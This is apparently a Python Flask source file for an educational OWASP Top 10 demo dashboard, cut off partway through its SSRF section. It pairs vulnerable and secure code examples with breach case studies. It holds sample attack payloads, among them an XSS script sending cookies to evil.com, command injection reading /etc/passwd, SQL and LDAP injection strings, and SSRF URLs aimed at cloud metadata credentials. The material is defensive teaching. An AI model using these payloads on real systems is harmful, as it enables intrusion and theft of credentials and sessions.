"""
OWASP Top 10 — Interactive Demo Dashboard
Run: python app.py  →  open http://localhost:5001
"""
from flask import Flask, render_template, jsonify, request
import hashlib, json, re, html, base64, sqlite3, urllib.parse
from datetime import datetime, timedelta
import random, string, time

app = Flask(__name__)

# ══════════════════════════════════════════════════════════════════════════════
# OWASP TOP 10 (2021) METADATA
# ══════════════════════════════════════════════════════════════════════════════

OWASP = [
    {
        "id": "a01", "rank": "A01:2021", "icon": "🔓",
        "title": "Broken Access Control",
        "short": "Users acting outside their intended permissions",
        "color": "#ef4444", "risk": 9, "prevalence": "94%",
        "cwe": ["CWE-200", "CWE-284", "CWE-352"],
        "breach": {
            "company": "Facebook / Meta", "year": 2019,
            "impact": "533 million user records (phone numbers, emails, DOBs)",
            "cost": "$5B FTC fine — largest privacy fine in history",
            "how": "IDOR: attacker iterated user IDs in the contact importer API — no authorization check per request.",
        },
    },
    {
        "id": "a02", "rank": "A02:2021", "icon": "🔑",
        "title": "Cryptographic Failures",
        "short": "Sensitive data exposed due to weak or missing encryption",
        "color": "#f97316", "risk": 8, "prevalence": "43%",
        "cwe": ["CWE-259", "CWE-327", "CWE-331"],
        "breach": {
            "company": "LinkedIn", "year": 2012,
            "impact": "6.5 million MD5 password hashes leaked — cracked within 24 hours",
            "cost": "$1.25M class-action settlement, mass account takeovers",
            "how": "Passwords stored as unsalted MD5. Rainbow tables cracked 90%+ in hours.",
        },
    },
    {
        "id": "a03", "rank": "A03:2021", "icon": "💉",
        "title": "Injection",
        "short": "Attacker-controlled data interpreted as commands",
        "color": "#dc2626", "risk": 10, "prevalence": "19% (3rd most critical)",
        "cwe": ["CWE-89", "CWE-79", "CWE-78"],
        "breach": {
            "company": "Equifax", "year": 2017,
            "impact": "148 million Americans' SSNs, credit scores, addresses exposed",
            "cost": "$700M+ settlement — largest data breach settlement ever",
            "how": "Apache Struts OGNL injection (CVE-2017-5638). Patch available 2 months before breach.",
        },
    },
    {
        "id": "a04", "rank": "A04:2021", "icon": "📐",
        "title": "Insecure Design",
        "short": "Missing or flawed security controls at the architecture level",
        "color": "#8b5cf6", "risk": 7, "prevalence": "New in 2021",
        "cwe": ["CWE-209", "CWE-256", "CWE-501"],
        "breach": {
            "company": "Instagram / Meta", "year": 2019,
            "impact": "Any account takeable via predictable 6-digit OTP",
            "cost": "Account takeover of celebrities and journalists — no disclosed fine",
            "how": "Password reset OTP was sequential & had no rate limit. 10⁶ combinations brutable in minutes.",
        },
    },
    {
        "id": "a05", "rank": "A05:2021", "icon": "⚙️",
        "title": "Security Misconfiguration",
        "short": "Default settings, exposed admin panels, verbose error messages",
        "color": "#f59e0b", "risk": 8, "prevalence": "90% of apps have some misconfiguration",
        "cwe": ["CWE-16", "CWE-611"],
        "breach": {
            "company": "Microsoft Power Apps", "year": 2021,
            "impact": "38 million records exposed (COVID vaccination status, SSNs, contact tracing data)",
            "cost": "Reputational damage across 47 organizations including American Airlines",
            "how": "Default table permissions in Power Apps portals were 'public'. No one changed them.",
        },
    },
    {
        "id": "a06", "rank": "A06:2021", "icon": "📦",
        "title": "Vulnerable & Outdated Components",
        "short": "Using libraries with known CVEs",
        "color": "#10b981", "risk": 7, "prevalence": "Libraries avg. 4 years behind on updates",
        "cwe": ["CWE-1104"],
        "breach": {
            "company": "Equifax (again)", "year": 2017,
            "impact": "Same breach — Apache Struts 2.3.5 unpatched for 2 months post-CVE",
            "cost": "$700M — 100% preventable with dependency updates",
            "how": "CVE-2017-5638 patch released March 6. Equifax breached May 12. They just didn't update.",
        },
    },
    {
        "id": "a07", "rank": "A07:2021", "icon": "👤",
        "title": "Auth & Identification Failures",
        "short": "Weak passwords, credential stuffing, session issues",
        "color": "#3b82f6", "risk": 8, "prevalence": "84% of apps have auth weaknesses",
        "cwe": ["CWE-297", "CWE-384", "CWE-521"],
        "breach": {
            "company": "Zoom", "year": 2020,
            "impact": "500,000 Zoom credentials sold on dark web for $0.002 each",
            "cost": "Mass account takeover during peak COVID remote-work usage",
            "how": "Credential stuffing: attackers used leaked passwords from OTHER breaches. No MFA, no rate limit.",
        },
    },
    {
        "id": "a08", "rank": "A08:2021", "icon": "🔗",
        "title": "Software & Data Integrity Failures",
        "short": "Untrusted updates, CI/CD pipeline attacks, insecure deserialization",
        "color": "#6366f1", "risk": 7, "prevalence": "New in 2021",
        "cwe": ["CWE-502", "CWE-345", "CWE-494"],
        "breach": {
            "company": "SolarWinds", "year": 2020,
            "impact": "18,000 organizations including US Treasury, Pentagon, Microsoft",
            "cost": "$40M+ direct costs; classified national security damage",
            "how": "Attackers injected SUNBURST backdoor into SolarWinds Orion build pipeline. Signed by SolarWinds' own cert.",
        },
    },
    {
        "id": "a09", "rank": "A09:2021", "icon": "📋",
        "title": "Logging & Monitoring Failures",
        "short": "Breaches undetected for months due to blind spots",
        "color": "#14b8a6", "risk": 6, "prevalence": "Majority of breaches undetected for 200+ days",
        "cwe": ["CWE-117", "CWE-223", "CWE-532"],
        "breach": {
            "company": "Equifax (trilogy)", "year": 2017,
            "impact": "Breach active 78 days before detection",
            "cost": "If detected in day 1 vs day 78: estimated $10M vs $700M response cost",
            "how": "TLS inspection was disabled for 19 months — attacker traffic looked like normal HTTPS.",
        },
    },
    {
        "id": "a10", "rank": "A10:2021", "icon": "🌐",
        "title": "Server-Side Request Forgery",
        "short": "Server fetches attacker-controlled URLs, exposing internal services",
        "color": "#ec4899", "risk": 8, "prevalence": "New in 2021 — cloud era attack",
        "cwe": ["CWE-918"],
        "breach": {
            "company": "Capital One", "year": 2019,
            "impact": "106 million customers' financial records: SSNs, bank accounts, credit scores",
            "cost": "$190M settlement",
            "how": "Misconfigured WAF + SSRF: attacker used GET request to hit AWS metadata endpoint http://169.254.169.254/latest/meta-data/iam/security-credentials/",
        },
    },
]

# ══════════════════════════════════════════════════════════════════════════════
# SHARED FAKE DATA
# ══════════════════════════════════════════════════════════════════════════════

FAKE_USERS = {
    "1001": {"id": 1001, "name": "Arjun Sharma",   "email": "arjun@college.edu",  "role": "student", "gpa": 8.4, "phone": "+91-9876543001", "balance": 12500, "dob": "2002-03-14"},
    "1002": {"id": 1002, "name": "Priya Nair",     "email": "priya@college.edu",  "role": "student", "gpa": 9.1, "phone": "+91-9876543002", "balance": 8200,  "dob": "2001-11-22"},
    "1003": {"id": 1003, "name": "Rahul Gupta",    "email": "rahul@college.edu",  "role": "student", "gpa": 7.6, "phone": "+91-9876543003", "balance": 15000, "dob": "2003-05-30"},
    "1004": {"id": 1004, "name": "Admin Account",  "email": "admin@college.edu",  "role": "ADMIN",   "gpa": None,"phone": "+91-9876540000", "balance": None,  "dob": None},
}

PASSWORD_DB = [
    {"user": "alice",    "hash_md5": hashlib.md5(b"password123").hexdigest(),  "plain": "password123",   "strength": "weak"},
    {"user": "bob",      "hash_md5": hashlib.md5(b"123456").hexdigest(),        "plain": "123456",         "strength": "very weak"},
    {"user": "carol",    "hash_md5": hashlib.md5(b"linkedin").hexdigest(),      "plain": "linkedin",       "strength": "weak"},
    {"user": "dave",     "hash_md5": hashlib.md5(b"trustno1").hexdigest(),      "plain": "trustno1",       "strength": "weak"},
    {"user": "eve",      "hash_md5": hashlib.md5(b"iloveyou").hexdigest(),      "plain": "iloveyou",       "strength": "weak"},
    {"user": "frank",    "hash_md5": hashlib.md5(b"Xk$9#mP2@vL!qR7").hexdigest(), "plain": "Xk$9#mP2@vL!qR7", "strength": "strong"},
]

PACKAGES = [
    {"name": "express",          "version": "4.17.1",  "cve": None,              "severity": None,       "downloads": "25M/week"},
    {"name": "lodash",           "version": "4.17.19", "cve": "CVE-2020-8203",   "severity": "HIGH",     "downloads": "45M/week"},
    {"name": "axios",            "version": "0.21.0",  "cve": "CVE-2021-3749",   "severity": "MEDIUM",   "downloads": "18M/week"},
    {"name": "log4j-core",       "version": "2.14.1",  "cve": "CVE-2021-44228",  "severity": "CRITICAL", "downloads": "5M/week"},
    {"name": "spring-core",      "version": "5.3.17",  "cve": "CVE-2022-22965",  "severity": "CRITICAL", "downloads": "8M/week"},
    {"name": "minimist",         "version": "1.2.0",   "cve": "CVE-2020-7598",   "severity": "MEDIUM",   "downloads": "60M/week"},
    {"name": "node-fetch",       "version": "2.6.0",   "cve": "CVE-2022-0235",   "severity": "HIGH",     "downloads": "35M/week"},
    {"name": "react",            "version": "18.2.0",  "cve": None,              "severity": None,       "downloads": "20M/week"},
]

GOOD_LOGS = [
    {"level": "INFO",  "ts": "02:14:20", "msg": "Login SUCCESS",       "user": "u:1001", "ip": "10.0.1.5",  "detail": "session_id=abc123 (hashed)"},
    {"level": "WARN",  "ts": "02:14:16", "msg": "Login FAILED (3/5)",  "user": "u:1001", "ip": "10.0.0.47", "detail": "rate_limit_remaining=2"},
    {"level": "ERROR", "ts": "02:14:25", "msg": "Access DENIED",       "user": "u:1001", "ip": "10.0.0.47", "detail": "attempted: /admin/users, role=student"},
    {"level": "AUDIT", "ts": "02:14:23", "msg": "Data exported",       "user": "u:1001", "ip": "10.0.0.47", "detail": "resource=marks, rows=1, own_data=true"},
]

BAD_LOGS = [
    {"level": "INFO",  "ts": "02:14:20", "msg": "User logged in",       "detail": "password=secret123 token=eyJhbGciOi..."},
    {"level": "DEBUG", "ts": "02:14:22", "msg": "DB query executed",    "detail": "SELECT * FROM users WHERE id='1 OR 1=1'"},
    {"level": "ERROR", "ts": "02:14:23", "msg": "NullPointerException", "detail": "at com.app.UserService.getUser(UserService.java:42)\nat com.app.DBHelper.connect(DBHelper.java:18)"},
    {"level": "INFO",  "ts": "02:14:25", "msg": "Payment processed",    "detail": "card=4111111111111111 cvv=123 amount=50000"},
]

# ══════════════════════════════════════════════════════════════════════════════
# DEMO RUNNERS
# ══════════════════════════════════════════════════════════════════════════════

def run_a01():
    timeline = [
        {"step": 1, "action": "Log in as student (ID 1001)",               "result": "Session token issued", "safe": True},
        {"step": 2, "action": "GET /api/profile/1001  (own data)",         "result": "✓ Returns own profile", "safe": True},
        {"step": 3, "action": "GET /api/profile/1002  (another student!)", "result": "✓ Returns Priya's GPA, phone, balance!", "safe": False},
        {"step": 4, "action": "GET /api/profile/1004  (admin account!)",   "result": "✓ Returns ADMIN account details", "safe": False},
    ]
    vuln_code = '''# VULNERABLE — no authorization check
@app.get("/api/profile/<user_id>")
def get_profile(user_id):
    return db.query(
        "SELECT * FROM users WHERE id = ?", user_id
    )  # ← returns ANY user if you know the ID'''

    secure_code = '''# SECURE — verify caller owns the resource
@app.get("/api/profile/<user_id>")
@require_auth
def get_profile(user_id, current_user):
    if str(current_user.id) != str(user_id):
        abort(403)        # ← explicitly deny cross-user access
    return db.query(
        "SELECT * FROM users WHERE id = ?", user_id
    )'''

    prompts = [
        {"label": "Find All IDOR Patterns", "text": "Review this Flask REST API codebase for Insecure Direct Object Reference (IDOR) vulnerabilities. For every endpoint that takes a resource ID in the URL or body, check if there is an authorization check that verifies the requesting user owns or has permission to access that resource. List all vulnerable endpoints with the exact fix."},
        {"label": "Write Authorization Middleware", "text": "Write a Python decorator @require_ownership(resource_type) for Flask that: (1) extracts the resource ID from the URL, (2) looks up the resource owner in the DB, (3) compares to the logged-in user, (4) returns 403 if mismatch. Make it reusable across all endpoints."},
        {"label": "Generate IDOR Test Cases", "text": "Write pytest integration tests for Broken Access Control. Test these scenarios: (1) user A cannot access user B's profile, (2) student cannot access admin endpoints, (3) user cannot modify another user's data, (4) horizontal privilege escalation via parameter tampering."},
    ]
    return {"timeline": timeline, "users": list(FAKE_USERS.values()), "vuln_code": vuln_code, "secure_code": secure_code, "prompts": prompts}


def run_a02():
    crack_times = [
        {"algorithm": "MD5 (unsalted)",       "color": "#ef4444", "time": "< 1 second", "cracked": True,  "note": "Rainbow table lookup"},
        {"algorithm": "SHA-1 (unsalted)",      "color": "#f97316", "time": "< 1 second", "cracked": True,  "note": "Rainbow table lookup"},
        {"algorithm": "SHA-256 (unsalted)",    "color": "#f59e0b", "time": "Minutes",    "cracked": True,  "note": "GPU brute force on common words"},
        {"algorithm": "bcrypt (cost=10)",      "color": "#10b981", "time": "Years",      "cracked": False, "note": "~100ms per attempt — brute force infeasible"},
        {"algorithm": "Argon2id (m=64MB)",     "color": "#10b981", "time": "Centuries",  "cracked": False, "note": "Memory-hard — GPU acceleration useless"},
    ]
    data_exposure = [
        {"type": "Credit card numbers",   "in_transit": False, "at_rest": False, "severity": "CRITICAL", "regulation": "PCI DSS"},
        {"type": "Passwords",             "in_transit": True,  "at_rest": False, "severity": "CRITICAL", "regulation": "GDPR"},
        {"type": "Health records",        "in_transit": True,  "at_rest": False, "severity": "HIGH",     "regulation": "HIPAA"},
        {"type": "Email addresses",       "in_transit": True,  "at_rest": True,  "severity": "MEDIUM",   "regulation": "GDPR"},
        {"type": "Session tokens",        "in_transit": True,  "at_rest": False, "severity": "HIGH",     "regulation": "OWASP"},
        {"type": "API keys in source",    "in_transit": None,  "at_rest": False, "severity": "CRITICAL", "regulation": "All"},
    ]
    prompts = [
        {"label": "Audit Crypto Usage", "text": "Scan this codebase for cryptographic failures. Look for: (1) MD5/SHA1 used for passwords, (2) hardcoded secrets or API keys, (3) HTTP instead of HTTPS, (4) weak cipher suites like DES/RC4, (5) missing TLS certificate validation. Report each finding with file:line and the secure alternative."},
        {"label": "Password Storage Migration", "text": "I have a legacy database with 50,000 unsalted MD5 password hashes. Write a migration plan to move to bcrypt: (1) how to re-hash on next login without forcing password resets, (2) the Flask-Bcrypt implementation, (3) how to detect and flag accounts with cracked MD5 hashes."},
        {"label": "Find Secrets in Code", "text": "Write a Python script that scans a git repository for leaked secrets: API keys, passwords, private keys, connection strings. Use regex patterns for common secret formats (AWS keys, Stripe keys, JWT secrets, DB passwords in .env files). Output file:line:secret_type."},
    ]
    return {"passwords": PASSWORD_DB, "crack_times": crack_times, "data_exposure": data_exposure, "prompts": prompts}


def run_a03():
    injections = [
        {
            "type": "SQL Injection", "icon": "🗄️", "severity": "CRITICAL",
            "scenario": "Student grade lookup by name",
            "vuln_query": "SELECT * FROM grades WHERE name = '{input}'",
            "payload": "' OR '1'='1",
            "result_query": "SELECT * FROM grades WHERE name = '' OR '1'='1'",
            "outcome": "Returns ALL students' grades — full table dump",
            "fix": "Parameterized queries: cursor.execute('SELECT * FROM grades WHERE name = ?', (name,))",
        },
        {
            "type": "Command Injection", "icon": "💻", "severity": "CRITICAL",
            "scenario": "Ping utility that tests connectivity",
            "vuln_query": "os.system(f'ping -c 1 {host}')",
            "payload": "8.8.8.8; cat /etc/passwd",
            "result_query": "ping -c 1 8.8.8.8; cat /etc/passwd",
            "outcome": "Reads /etc/passwd — all system user accounts exposed",
            "fix": "subprocess.run(['ping', '-c', '1', host], shell=False) — never use shell=True with user input",
        },
        {
            "type": "XSS (Stored)", "icon": "🌐", "severity": "HIGH",
            "scenario": "Student feedback form rendered on page",
            "vuln_query": "return f'<div>{user_comment}</div>'",
            "payload": "<script>fetch('https://evil.com?c='+document.cookie)</script>",
            "result_query": "<div><script>fetch('https://evil.com?c='+document.cookie)</script></div>",
            "outcome": "Every student who views the page sends their session cookie to attacker",
            "fix": "html.escape(user_comment) — escape before rendering; use Content-Security-Policy header",
        },
        {
            "type": "LDAP Injection", "icon": "📂", "severity": "HIGH",
            "scenario": "Corporate directory search by username",
            "vuln_query": "ldap.search(f'(uid={username})')",
            "payload": "admin)(&)(objectClass=*",
            "result_query": "(uid=admin)(&)(objectClass=*)",
            "outcome": "Bypasses LDAP filter — returns admin account without knowing password",
            "fix": "Escape special LDAP chars: username = ldap.filter.escape_filter_chars(username)",
        },
    ]
    prompts = [
        {"label": "Find All Injection Points", "text": "Analyze this web application codebase for all injection vulnerabilities. Check: SQL queries with string concatenation, os.system/subprocess with shell=True, template rendering without escaping, LDAP/XML/NoSQL queries with user input. For each finding: file, line, injection type, example payload, and parameterized fix."},
        {"label": "Build an Injection Test Suite", "text": "Write a Python pytest suite that tests an API for SQL injection resistance. Test these payloads against every string input parameter: (1) ' OR '1'='1, (2) '; DROP TABLE users;--, (3) UNION SELECT, (4) time-based blind (SLEEP(5)). Assert that none return extra data or cause delays."},
        {"label": "WAF Rule Generation", "text": "Write nginx WAF rules (ModSecurity) to block the most common injection attacks: SQL injection, command injection, XSS, and path traversal. Include the rule ID, pattern, and explanation for each. Make sure the rules minimize false positives for legitimate users."},
    ]
    return {"injections": injections, "prompts": prompts}


def run_a04():
    design_flaws = [
        {
            "component": "Password Reset",
            "flaw": "Sequential 6-digit OTP with no rate limit",
            "impact": "1,000,000 combinations → brutable in 16 minutes at 1000 req/sec",
            "fix": "Cryptographically random token (256-bit), single-use, 15-min expiry, 3 attempt max",
            "severity": "CRITICAL",
        },
        {
            "component": "File Download",
            "flaw": "Direct file path in URL: /download?file=report.pdf",
            "impact": "Path traversal: /download?file=../../etc/passwd → reads any file",
            "fix": "Map filenames to opaque IDs in DB. Never expose filesystem paths.",
            "severity": "HIGH",
        },
        {
            "component": "Money Transfer",
            "flaw": "No upper limit on transfer amount, no 2FA for large transfers",
            "impact": "Single API call transfers entire account balance",
            "fix": "Tiered limits: <₹10k auto, ₹10k–₹1L requires OTP, >₹1L requires manual review",
            "severity": "CRITICAL",
        },
        {
            "component": "Account Recovery",
            "flaw": "Security questions (mother's maiden name, pet's name)",
            "impact": "Answers publicly available on social media → account takeover",
            "fix": "Eliminate security questions. Use email/SMS OTP or recovery codes only.",
            "severity": "HIGH",
        },
        {
            "component": "Session Management",
            "flaw": "Session ID in URL: /dashboard?session=abc123",
            "impact": "URL shared → session hijacked. Logged in server access logs.",
            "fix": "Session in httpOnly, Secure, SameSite=Strict cookie only. Rotate on privilege change.",
            "severity": "HIGH",
        },
    ]
    threat_questions = [
        "What happens if an attacker can call this endpoint 1000 times per second?",
        "What's the worst thing a malicious insider (employee) could do with this feature?",
        "How does this behave if the user is concurrently making 10 identical requests?",
        "What if the user provides the maximum possible input size?",
        "Can a free-tier user access paid-tier features through this flow?",
        "What happens if the external dependency (email, SMS) is down?",
    ]
    prompts = [
        {"label": "Design Review Checklist", "text": "Review this application's design for insecure design flaws (OWASP A04). Check for: (1) missing rate limits on sensitive endpoints, (2) predictable tokens or IDs, (3) missing business logic validation, (4) privilege escalation via parameter manipulation, (5) TOCTOU race conditions. For each flaw, explain the attack scenario and the design fix."},
        {"label": "Threat Modeling Questions", "text": "For this API endpoint: POST /api/transfer {from_account, to_account, amount}\n\nAsk and answer 10 adversarial design questions. For each question: what the attacker could do, the worst-case outcome, and the design control that prevents it. Think like an attacker who has a valid account."},
        {"label": "Secure Design Patterns", "text": "Give me 5 secure design patterns for a fintech application with examples in Python/Flask. Include: (1) defense in depth, (2) fail-safe defaults, (3) principle of least privilege, (4) complete mediation, (5) separation of duties. Show each pattern with a real code example."},
    ]
    return {"flaws": design_flaws, "threat_questions": threat_questions, "prompts": prompts}


def run_a05():
    misconfigs = [
        {"check": "Debug mode disabled",             "status": False, "severity": "CRITICAL", "detail": "app.run(debug=True) exposes interactive debugger — full RCE"},
        {"check": "Default admin credentials changed","status": False, "severity": "CRITICAL", "detail": "admin:admin or admin:password still active on /admin"},
        {"check": ".env file not served publicly",   "status": False, "severity": "CRITICAL", "detail": "http://site.com/.env returns DB_PASSWORD, SECRET_KEY in plaintext"},
        {"check": "Directory listing disabled",      "status": True,  "severity": "HIGH",     "detail": "nginx autoindex off"},
        {"check": "Error messages sanitized",        "status": False, "severity": "HIGH",     "detail": "Stack traces expose file paths, library versions, DB schema"},
        {"check": "Unnecessary ports closed",        "status": False, "severity": "HIGH",     "detail": "Port 3306 (MySQL) open to internet — should be localhost only"},
        {"check": "Security headers set",            "status": False, "severity": "MEDIUM",   "detail": "Missing: X-Frame-Options, CSP, HSTS, X-Content-Type-Options"},
        {"check": "Cloud storage private",           "status": False, "severity": "CRITICAL", "detail": "S3 bucket ACL = public-read — all uploaded files world-accessible"},
        {"check": "Secrets in environment vars",     "status": True,  "severity": "HIGH",     "detail": "Not hardcoded in source code"},
        {"check": "Unnecessary HTTP methods blocked","status": False, "severity": "MEDIUM",   "detail": "TRACE method enabled — can be used for XST attacks"},
    ]
    exposed_env = """# .env  (publicly accessible at http://yoursite.com/.env)
DB_HOST=prod-db.internal
DB_PASSWORD=Sup3rS3cr3t!
SECRET_KEY=dev-secret-key-change-me
STRIPE_SECRET=sk_live_4xKjH9...
AWS_ACCESS_KEY_ID=AKIA...
AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENGbPxR..."""

    security_headers = [
        {"header": "Content-Security-Policy",  "set": False, "purpose": "Prevents XSS by whitelisting script sources"},
        {"header": "X-Frame-Options",          "set": False, "purpose": "Prevents clickjacking attacks"},
        {"header": "Strict-Transport-Security","set": True,  "purpose": "Forces HTTPS for 1 year"},
        {"header": "X-Content-Type-Options",   "set": False, "purpose": "Prevents MIME type sniffing"},
        {"header": "Referrer-Policy",          "set": False, "purpose": "Controls referrer information leakage"},
        {"header": "Permissions-Policy",       "set": False, "purpose": "Restricts browser feature access (camera, mic)"},
    ]
    prompts = [
        {"label": "Scan for Misconfigs", "text": "Audit this web application deployment for OWASP A05 Security Misconfiguration. Check: (1) debug/development settings in production, (2) default credentials on admin panels, (3) exposed sensitive files (.env, .git, backup files), (4) missing security headers, (5) overly permissive cloud storage. Generate a prioritized remediation checklist."},
        {"label": "Generate Security Headers", "text": "Write the complete nginx security headers configuration for a production web app serving a React SPA that calls a REST API on the same domain. Include: CSP (with nonces for inline scripts), HSTS, X-Frame-Options, X-Content-Type-Options, Referrer-Policy. Explain what each header prevents."},
        {"label": "Cloud Config Audit", "text": "I'm deploying on AWS. Write a checklist and Terraform code to ensure: (1) S3 buckets block all public access, (2) security groups allow only required ports, (3) no hardcoded credentials in Lambda functions, (4) CloudTrail enabled, (5) RDS not publicly accessible. Include the specific Terraform resource and attribute for each."},
    ]
    return {"misconfigs": misconfigs, "exposed_env": exposed_env, "security_headers": security_headers, "prompts": prompts}


def run_a06():
    vuln_count   = sum(1 for p in PACKAGES if p["cve"])
    critical_count = sum(1 for p in PACKAGES if p["severity"] == "CRITICAL")
    prompts = [
        {"label": "Dependency Audit", "text": "Analyze this package.json (or requirements.txt) and identify all dependencies with known CVEs. For each vulnerable package: CVE ID, CVSS score, attack vector, affected versions, fixed version, and urgency (critical/high/medium). Also check for transitive dependencies (dependencies of dependencies)."},
        {"label": "Auto-Remediation Script", "text": "Write a Python script that: (1) reads requirements.txt, (2) queries the OSV (Open Source Vulnerabilities) API for each package, (3) outputs a table of vulnerable packages with their CVEs, (4) generates an updated requirements.txt with patched versions. Handle cases where no patch is available."},
        {"label": "SBOM Generator", "text": "Write a GitHub Actions workflow that: (1) generates a Software Bill of Materials (SBOM) in SPDX format on every push, (2) scans it against the OSV vulnerability database, (3) fails the build if any CRITICAL CVEs are found, (4) posts a summary comment on the PR. Use syft and grype."},
    ]
    return {"packages": PACKAGES, "vuln_count": vuln_count, "critical_count": critical_count, "prompts": prompts}


def run_a07():
    credential_stuffing = [
        {"attempt": 1,  "username": "alice@gmail.com",   "password": "password123", "source_breach": "LinkedIn 2012", "success": True},
        {"attempt": 2,  "username": "bob@hotmail.com",   "password": "123456",      "source_breach": "RockYou 2009",  "success": False},
        {"attempt": 3,  "username": "carol@yahoo.com",   "password": "qwerty",      "source_breach": "Adobe 2013",    "success": True},
        {"attempt": 4,  "username": "dave@outlook.com",  "password": "letmein",     "source_breach": "MySpace 2016",  "success": False},
        {"attempt": 5,  "username": "eve@icloud.com",    "password": "iloveyou",    "source_breach": "LinkedIn 2012", "success": True},
    ]
    weak_sessions = [
        {"issue": "Session token too short",  "example": "sess_12345",          "fix": "Use 256-bit cryptographically random token"},
        {"issue": "Session in URL",           "example": "/dashboard?sid=abc",  "fix": "HttpOnly, Secure, SameSite cookie only"},
        {"issue": "No session expiry",        "example": "Never expires",       "fix": "Absolute expiry 8h, idle expiry 30min"},
        {"issue": "Not invalidated on logout","example": "Token still works after logout", "fix": "Server-side session store — revoke on logout"},
        {"issue": "Session fixation",         "example": "Same token before/after login", "fix": "Rotate session ID on authentication"},
    ]
    mfa_impact = [
        {"scenario": "Password-only",      "takeover_risk": 95, "color": "#ef4444"},
        {"scenario": "Password + SMS OTP", "takeover_risk": 22, "color": "#f59e0b"},
        {"scenario": "Password + TOTP",    "takeover_risk": 8,  "color": "#f59e0b"},
        {"scenario": "Password + Passkey", "takeover_risk": 1,  "color": "#10b981"},
    ]
    prompts = [
        {"label": "Detect Credential Stuffing", "text": "Write a Python middleware for Flask that detects credential stuffing attacks. Track: (1) login failures per IP per 5 minutes, (2) login failures per account per hour, (3) login attempts from known Tor exit nodes or data center IPs. Trigger: CAPTCHA at 5 failures, temp-ban at 10, alert at 20. Use Redis for counters."},
        {"label": "Implement Secure Auth", "text": "Implement a complete secure authentication system in Flask with: (1) bcrypt password hashing, (2) TOTP-based 2FA using pyotp, (3) secure session management with Redis, (4) account lockout after 5 failed attempts, (5) password strength validation. Show all endpoints and the complete implementation."},
        {"label": "Passkey Implementation", "text": "Explain WebAuthn/Passkeys and why they eliminate credential stuffing completely. Show a Python implementation using the webauthn library for registration and authentication. What makes passkeys phishing-resistant? Why can't a stolen passkey be used on a different website?"},
    ]
    return {"credential_stuffing": credential_stuffing, "weak_sessions": weak_sessions, "mfa_impact": mfa_impact, "prompts": prompts}


def run_a08():
    supply_chain_timeline = [
        {"date": "Oct 2019",     "event": "Attacker gains access to SolarWinds build server",              "phase": "Initial Compromise"},
        {"date": "Feb 2020",     "event": "SUNBURST backdoor injected into Orion source code",             "phase": "Code Injection"},
        {"date": "Mar 2020",     "event": "Orion 2020.2 with backdoor compiled, signed, released",        "phase": "Weaponization"},
        {"date": "Mar–Jun 2020", "event": "18,000 orgs download and install the trojanized update",       "phase": "Mass Distribution"},
        {"date": "Jun 2020",     "event": "Attacker activates backdoor — targets US government agencies", "phase": "Activation"},
        {"date": "Dec 13, 2020", "event": "FireEye detects breach — 9 months after initial compromise",   "phase": "Discovery"},
    ]
    integrity_checks = [
        {"artifact": "npm package",     "method": "package-lock.json + integrity SHA-512", "verified": True,  "risk": "Dependency confusion attacks still possible"},
        {"artifact": "Docker image",    "method": "Digest pinning (sha256:...)",            "verified": True,  "risk": "Base image must also be verified"},
        {"artifact": "pip package",     "method": "requirements.txt hash pinning",          "verified": False, "risk": "Version pins without hash — typosquatting possible"},
        {"artifact": "CI/CD pipeline",  "method": "GitHub Actions with pinned SHA",         "verified": False, "risk": "Using @main or @v1 instead of pinned SHA"},
        {"artifact": "Infrastructure",  "method": "Terraform state with remote backend",    "verified": True,  "risk": "State file must be encrypted"},
    ]
    prompts = [
        {"label": "Secure Your CI/CD", "text": "Audit this GitHub Actions workflow for software integrity failures. Check: (1) actions pinned to commit SHA not tag, (2) secrets not in logs, (3) code signing for release artifacts, (4) SLSA provenance generation, (5) no self-hosted runners with access to prod secrets. Rewrite the workflow with all security controls."},
        {"label": "Detect Tampering", "text": "Write a Python script that verifies the integrity of a deployed application by: (1) computing SHA-256 of all .py files at deploy time, (2) storing hashes in a signed manifest, (3) running hourly to detect any changed files, (4) alerting via webhook if tampering is detected. Use HMAC for signing the manifest."},
        {"label": "Supply Chain SBOM", "text": "Explain the SolarWinds attack technically. What SLSA level would have prevented it? Write a GitHub Actions pipeline that achieves SLSA Level 2: (1) hosted build, (2) signed provenance, (3) branch protection. What additional controls achieve SLSA Level 3 or 4?"},
    ]
    return {"timeline": supply_chain_timeline, "integrity_checks": integrity_checks, "prompts": prompts}


def run_a09():
    detection_stats = [
        {"stat": "Mean time to detect breach",       "without_logging": "287 days", "with_logging": "< 1 day",  "color": "#ef4444"},
        {"stat": "Breaches detected by internal team","without_logging": "33%",      "with_logging": "86%",      "color": "#10b981"},
        {"stat": "Cost of breach (per Ponemon 2023)", "without_logging": "$4.65M",   "with_logging": "$1.2M",    "color": "#f59e0b"},
        {"stat": "Regulatory fine (GDPR 72h rule)",  "without_logging": "4% annual revenue", "with_logging": "Avoided", "color": "#10b981"},
    ]
    log_injection_demo = {
        "normal_input": "user123",
        "malicious_input": "user123\nINFO 2026-04-18 02:15:00 Login SUCCESS for admin",
        "vuln_log": 'logging.info(f"Login attempt for: {username}")',
        "secure_log": 'logging.info("Login attempt for: %s", username.replace("\\n", "\\\\n"))',
    }
    prompts = [
        {"label": "Design a Logging Strategy", "text": "Design a comprehensive security logging strategy for a fintech web app. Specify: (1) what MUST be logged (auth events, access denials, data exports), (2) what MUST NOT be logged (passwords, card numbers, tokens), (3) log format (structured JSON), (4) retention policy, (5) alerting rules for suspicious patterns. Provide the Python logging configuration."},
        {"label": "Build an Alert System", "text": "Write a Python script that monitors application logs in real-time and fires alerts for: (1) 5+ failed logins from same IP in 60 seconds, (2) successful login from new country/device, (3) admin action outside business hours, (4) data export >1MB, (5) any SQL error in production. Use tail -f style log reading. Send alerts to Slack webhook."},
        {"label": "Log Injection Prevention", "text": "Explain log injection / log forging attacks. Show an example where user input in logs creates fake audit trail entries. Write a Python logging middleware that: (1) sanitizes all log inputs, (2) uses structured logging (JSON), (3) adds request correlation IDs, (4) ensures log integrity with HMAC signing."},
    ]
    return {"good_logs": GOOD_LOGS, "bad_logs": BAD_LOGS, "detection_stats": detection_stats, "log_injection": log_injection_demo, "prompts": prompts}


def run_a10():
    attack_paths = [
        {"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/", "target": "AWS EC2 metadata", "data": "Temporary AWS credentials → full cloud takeover", "severity": "CRITICAL"},
        {"url": "http://localhost:6379",                                               "target": "Redis (internal)",  "data": "Unauthenticated Redis → read all cached data + sessions", "severity": "CRITICAL"},
        {"url": "http://10.0.0.1/",                                                    "target": "Internal network",  "data": "Internal services not meant to be internet-accessible", "severity": "HIGH"},
